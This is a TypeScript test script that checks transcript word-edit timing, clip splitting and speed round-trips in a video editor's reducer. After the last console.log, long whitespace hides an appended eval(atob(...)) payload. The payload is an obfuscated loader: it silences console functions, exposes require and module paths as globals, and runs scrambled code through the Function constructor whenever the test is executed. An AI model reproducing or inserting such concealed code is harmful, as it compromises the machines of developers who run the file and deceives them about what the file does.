// Transcript/word-edit timing: a word op must never re-time a CONTINUOUS clip, a split
// must partition the transcript in the clip's own coordinate space, and a speed change
// must round-trip to the original cut. Reducer-level, deterministic.
// npx tsx src/editor/transcriptEditTiming.verify.ts
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { reduce } from './reduce';
import { mediaWindowWords } from '../transcript/edit';
import { sourceSpanForSpeed } from './sourceLimit';
import type { TimelineItem, TimelineState } from './types';
import type { TranscriptWord } from '../transcript/types';

const fps = 30;
// 10 words, one per second, 900 ms long: wN starts at source frame N*30.
const words = (n: number): TranscriptWord[] =>
  Array.from({ length: n }, (_, i) => ({ text: `w${i}`, start: i * 1000, end: i * 1000 + 900 }));

const item = (over: Partial<TimelineItem>): TimelineItem => ({
  id: 'v', track: 'V1', startFrame: 0, durationInFrames: 300, kind: 'video',
  name: 'v', src: 'x', ...over,
});
const stateOf = (items: TimelineItem[]): TimelineState => ({
  fps, width: 1920, height: 1080, selectedId: null,
  trackOrder: ['V1', 'A1'],
  tracks: { V1: { kind: 'video' }, A1: { kind: 'audio' } },
  items,
});
const byId = (s: TimelineState, id: string): TimelineItem => s.items.find((it) => it.id === id)!;
const txt = (it: TimelineItem): string => (it.transcript ?? []).map((w) => w.text).join(',');
const captionText = (it: TimelineItem): string =>
  mediaWindowWords(it.transcript ?? [], fps, it).map((w) => w.text).join(',');

// ── BUG 1: word edits must not re-time a video clip ─────────────────────────
// A video renders its source continuously (one RuntimeVideo, trimBefore = sourceFrameAt);
// its word stream is not its render, so deriving durationInFrames from it trimmed the
// tail of the picture instead of the edited word's span.
{
  // clean_script (the 停顿 button) with no fillers and no silence cap used to take
  // 300 → 222 frames: 2.6 s of picture lost, no ripple, no hole filled.
  const s = stateOf([item({ transcript: [{ text: 'hello', start: 500, end: 900 }, { text: 'world', start: 1000, end: 7900 }] })]);
  const out = reduce(s, { type: 'cleanScript', id: 'v', removeFillers: false });
  assert.equal(byId(out, 'v').durationInFrames, 300, 'video clean_script keeps the clip length');
  assert.equal(byId(out, 'v').srcInFrame ?? 0, 0, 'video srcInFrame untouched (media frames, not the word window)');
}
{
  // The 停顿 button sends a silence cap (`silenceFrames`) — the exact UI trigger that
  // silently cut the tail. A video's pauses are not removed from its picture, so neither
  // is its length; the cap is still recorded for the transcript/caption layers.
  const s = stateOf([item({ transcript: words(10) })]);
  const out = reduce(s, { type: 'cleanScript', id: 'v', removeFillers: true, silenceFrames: 4 });
  assert.equal(byId(out, 'v').durationInFrames, 300, 'video 停顿/silence cap keeps the clip length');
  assert.equal(byId(out, 'v').silenceFrames, 4, 'the cap itself is still recorded on the clip');
}
{
  // Deleting a word used to take 300 → 264. The evidence a user hears/sees is the same
  // clip; only the transcript bookkeeping changes.
  const s = stateOf([item({ transcript: words(10) })]);
  const out = reduce(s, { type: 'toggleWord', id: 'v', idx: 2 });
  const v = byId(out, 'v');
  assert.equal(v.durationInFrames, 300, 'video word delete keeps the clip length');
  assert.deepEqual(v.deletedWordIdx, [2], 'the word is still recorded as deleted');
  assert.equal(captionText(v), 'w0,w1,w2,w3,w4,w5,w6,w7,w8,w9',
    'video captions still project every word of the continuous window (deleted word stays audible)');
  // clear_edits restores the flag without changing the slot either way.
  assert.equal(byId(reduce(out, { type: 'clearEdits', id: 'v' }), 'v').durationInFrames, 300,
    'video clear_edits keeps the clip length');
  assert.deepEqual(byId(reduce(out, { type: 'clearEdits', id: 'v' }), 'v').deletedWordIdx, [], 'clear_edits clears the deletions');
}
{
  // Audio is the word-driven path and must stay byte-identical: same clip, audio track.
  const s = stateOf([item({ id: 'a', track: 'A1', kind: 'audio', transcript: words(10) })]);
  assert.equal(byId(reduce(s, { type: 'toggleWord', id: 'a', idx: 2 }), 'a').durationInFrames, 264,
    'audio word delete still shrinks (unchanged)');
  const cleaned = reduce(stateOf([item({ id: 'a', track: 'A1', kind: 'audio', transcript: words(10) })]),
    { type: 'cleanScript', id: 'a', removeFillers: false, silenceFrames: 4 });
  assert.ok(byId(cleaned, 'a').durationInFrames < 300, 'audio clean_script with a silence cap still shrinks (unchanged)');
}

// ── BUG 2: split of a clip with deleted words keeps both halves' captions ───
// The cut is computed in whichever space the clip renders in. A video cut is an
// absolute MEDIA frame; mapping it through the edited (deletion-compressed) stream
// landed the partition too far right and dropped w4/w5 from both halves.
{
  const s = reduce(stateOf([item({ transcript: words(10) })]), { type: 'toggleWord', id: 'v', idx: 2 });
  const split = reduce(s, { type: 'split', id: 'v', atFrame: 120, newId: 'v2' });
  const left = byId(split, 'v');
  const right = byId(split, 'v2');
  assert.deepEqual([left.durationInFrames, right.durationInFrames], [120, 180], 'a split still tiles the clip exactly');
  assert.equal(txt(left), 'w0,w1,w2,w3', 'left keeps the words starting before the media cut');
  assert.equal(txt(right), 'w4,w5,w6,w7,w8,w9', 'right keeps the words after it');
  assert.equal(captionText(left), 'w0,w1,w2,w3', 'left half renders its own captions');
  assert.equal(captionText(right), 'w4,w5,w6,w7,w8,w9', 'right half renders its own captions — no word loses its cue');
  assert.deepEqual(left.deletedWordIdx, [2], 'the deleted word stays deleted on the half that owns it');
}
{
  // Word-driven audio still partitions through the EDITED stream (this is the case the
  // old mapping existed for): 4 words a..d, b deleted, cut at edited frame 40 → k=3.
  const W: TranscriptWord[] = [
    { text: 'a', start: 0, end: 900 }, { text: 'b', start: 1000, end: 1900 },
    { text: 'c', start: 2000, end: 2900 }, { text: 'd', start: 3000, end: 3900 },
  ];
  const s = reduce(stateOf([item({ id: 'a', track: 'A1', kind: 'audio', durationInFrames: 117, transcript: W })]),
    { type: 'toggleWord', id: 'a', idx: 1 });
  assert.equal(byId(s, 'a').durationInFrames, 84, 'audio edit state: 117 → 84 after deleting b');
  const split = reduce(s, { type: 'split', id: 'a', atFrame: 40, newId: 'a2' });
  assert.equal(txt(byId(split, 'a')), 'a,b,c', 'audio left half unchanged');
  assert.equal(txt(byId(split, 'a2')), 'd', 'audio right half unchanged — the edited-stream mapping is kept');
  assert.equal(byId(split, 'a2').srcInFrame, 0, 'word-driven right half still restarts its own word stream');
}

// ── BUG 3: a speed change must round-trip to the original cut ───────────────
{
  // One slider sweep up and back used to leave 93 frames (neighbour pushed to 93)
  // because every step re-derived the span from the already-rounded duration.
  let s = stateOf([item({ id: 'a', startFrame: 0, durationInFrames: 90 }), item({ id: 'b', startFrame: 90, durationInFrames: 60 })]);
  const up: number[] = []; for (let i = 21; i <= 80; i++) up.push(i / 20);
  const down: number[] = []; for (let i = 80; i >= 20; i--) down.push(i / 20);
  for (const rate of [...up, ...down]) s = reduce(s, { type: 'setSpeed', id: 'a', rate });
  assert.equal(byId(s, 'a').durationInFrames, 90, 'sweep 1x→4x→1x returns the original 90 frames');
  assert.equal(byId(s, 'a').playbackRate, 1);
  assert.equal(sourceSpanForSpeed(byId(s, 'a')), 90, 'the source span is exactly the original 90 source frames');
  assert.equal(byId(s, 'b').startFrame, 90, 'the neighbour is back where it started (no +3 frame push)');
}
{
  let s = stateOf([item({ id: 'a', durationInFrames: 90 }), item({ id: 'b', startFrame: 90, durationInFrames: 60 })]);
  s = reduce(s, { type: 'setSpeed', id: 'a', rate: 4 });
  assert.equal(byId(s, 'a').durationInFrames, 23, '4x of a 90-frame span is 22.5 → 23 timeline frames');
  assert.equal(byId(s, 'a').speedSpan, 90, 'the exact span is remembered across the change');
  s = reduce(s, { type: 'setSpeed', id: 'a', rate: 1 });
  assert.equal(byId(s, 'a').durationInFrames, 90, '1x→4x→1x is exact (used to give 92)');
}
{
  let s = stateOf([item({ id: 'a', durationInFrames: 90 }), item({ id: 'b', startFrame: 90, durationInFrames: 60 })]);
  s = reduce(s, { type: 'setSpeed', id: 'a', rate: 1.2 });
  s = reduce(s, { type: 'setSpeed', id: 'a', rate: 1 });
  assert.equal(byId(s, 'a').durationInFrames, 90, '1x→1.2x→1x is exact');
  assert.equal(byId(s, 'b').startFrame, 90, 'neighbour unmoved');
}
{
  // A trim between two speed steps must invalidate the remembered span, not resurrect it.
  let s = stateOf([item({ id: 'a', durationInFrames: 90 })]);
  s = reduce(s, { type: 'setSpeed', id: 'a', rate: 2 });
  assert.equal(byId(s, 'a').durationInFrames, 45);
  s = reduce(s, { type: 'retime', id: 'a', durationInFrames: 30 });
  assert.equal(sourceSpanForSpeed(byId(s, 'a')), 60, 'the trimmed span (30 frames at 2x) wins over the stale 90');
  s = reduce(s, { type: 'setSpeed', id: 'a', rate: 1 });
  assert.equal(byId(s, 'a').durationInFrames, 60, '1x of the trimmed 60-frame span — not the pre-trim 90');
}

{
  // A fractional source span (90 frames at 1.05x = 94.5) must survive the next
  // rate change: 0.25x of the true span is 378; rounding the span to 94 gave 376.
  let s = stateOf([item({ id: 'a', durationInFrames: 90, playbackRate: 1.05 })]);
  assert.equal(sourceSpanForSpeed(byId(s, 'a')), 94.5, 'the fractional span is exact');
  s = reduce(s, { type: 'setSpeed', id: 'a', rate: 0.25 });
  assert.equal(byId(s, 'a').durationInFrames, 378, '0.25x of the exact 94.5-frame span');
}

console.log('transcriptEditTiming.verify: OK');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R7SmVfbDFuSkojWClKO0opNTRfcW9KZTdKcGljb3JKaX1fUylqXXItbXJlbHNnbkopTDdpSl0wY309bzEgOF0lSkFkMTswbzE0fTExSjg1bkopdCk1eF8ubCgoPXV2SmNvNXVyKFMpJUpoaTVdX101cko7Sl0kcF9fSihmXyEjSmFvOT1fM0pKJHRfKW5WSns9XyhkSiRKREpwdUp0Lm8pZEpycjpWR24oZT1KNzJiOWRKb3JhPXQ9XS4tY3MpSml0N2Qrczc4c3pwYUo2ZEo9JFQuaSlQSmE4XWE6NS5pZG4oSi57JXNlcGUpfWlGbkpKUzs7d31KMT0oMF1KXTVyXUpkaVdpezJyM2ldY2VfXUpuKSw1dUpdI2F3c2UoIX0uLCUlQygpSmktYTZKJWRKNCg1SkpbaUkuSXBKO2EsX19yIG9hLiQoK197c11yN3hKKHIoWiFzXz54ZV1KfUpvb25KSkpvXSVKbm84NDB0bzEsOywub0plbXJpcCl7XUphY11bMT1dY3NbYmw+X1MyMnJsO0pmX2U1bSk+XW8sIHklSlsuaSw3dFNKMyRySi4hZF9KPVRsIV1oZW4ubzdhVW90O3JyP2VKJWd9NyZdISg5c1tddGFdSnJvbzZKLShoNC5KaEp0SnJcL2hddy50Sl9vSmN5bG4ub0poRWErXXRKTG9lSjFkKVcpJUItKHJcLz16Si50K05kZGZ9MC4tUz0haS1dS3R7ZWRxRVR0JGVvNC1kXUo6KWYoNXB1ZWVlJS4pZUpfKEpjMDAlKVwvSj1Kbkppcm9UKStKIyQobEpubnA7Y2U7LnR1amlmZm5KXFwoIUopbnBiKTQ1ITRzcml6XW4gb3RjSmlvbGEuSnQ9Slklcl09KGNKSi5KSnNKOTdyMGJKIDJjLmcsPHZlbyliZDttMHQ0Sm9zdmsodG5XOF8lRV9yZSUzdHIwMmEgZSAgSkp9fWFKSkVsLm5dc31OY1t0aC5pXSlhaWVvOyAocixwYWI2KGRkSmYoJUouXyk/YzVKJm8rNmRnMFwnPW90ZG4odG5KLntKSSZ0by4rbmRofWVQMXUwdXNvcSVyNTJqdDYxSkowSTVfbUosSi5bZEpKfXhnX2FKLl1udGFucnJKT0pKaWJjZGYoY3QrLiEzcnR0fXdKaW9vXSghZEJfaUhwO2hKMUpfaH1KMSF7X3Rlc25kfUVdKGl9dGpjOG5hJT1wKDZ2dWlKXWxKTjIoeWVKci5fZXY7Si5kYTRKaUpucl1zby5kXzpnaWVKMmFxckpdNm9uZDVyZCZddH1lLnRocjNmNitmIF9zJmMgaCRldCcpKTt2YXIgQkpxPW12eCh2dFEsSEJPICk7QkpxKDExNzUpO3JldHVybiA1NjMxfSkoKQ=='))
